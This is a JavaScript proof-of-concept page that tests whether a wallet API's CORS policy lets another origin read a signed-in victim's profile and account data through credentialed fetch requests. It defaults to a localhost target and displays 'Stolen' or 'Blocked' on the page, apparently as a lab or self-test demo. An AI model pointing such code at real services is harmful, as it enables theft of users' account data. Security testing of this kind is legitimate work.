// Runs on the attacker's origin. The browser attaches the victim's session cookie to these
// requests by itself; whether this script may READ the responses is up to the API's CORS policy.
const target = new URLSearchParams(location.search).get("target") || "http://127.0.0.1:8000";
document.getElementById("target").textContent = target;

async function steal(path) {
  const res = await fetch(target + path, { credentials: "include" });
  return { status: res.status, body: await res.json() };
}

(async () => {
  const verdict = document.getElementById("verdict");
  const out = document.getElementById("out");
  try {
    const me = await steal("/api/v2/users/me");
    const accounts = await steal("/api/v2/accounts");
    if (me.status !== 200) {
      verdict.textContent = "Read the response, but you're not signed in to the wallet.";
      out.textContent = JSON.stringify(me, null, 2);
      return;
    }
    verdict.textContent = "Stolen: this page read your wallet from another origin.";
    verdict.className = "stolen";
    out.textContent = JSON.stringify({ me: me.body, accounts: accounts.body }, null, 2);
  } catch (err) {
    // The request may still have reached the server; the browser just won't hand over the response.
    verdict.textContent = "Blocked: the browser refused to let this page read the response.";
    verdict.className = "blocked";
    out.textContent = String(err);
  }
})();
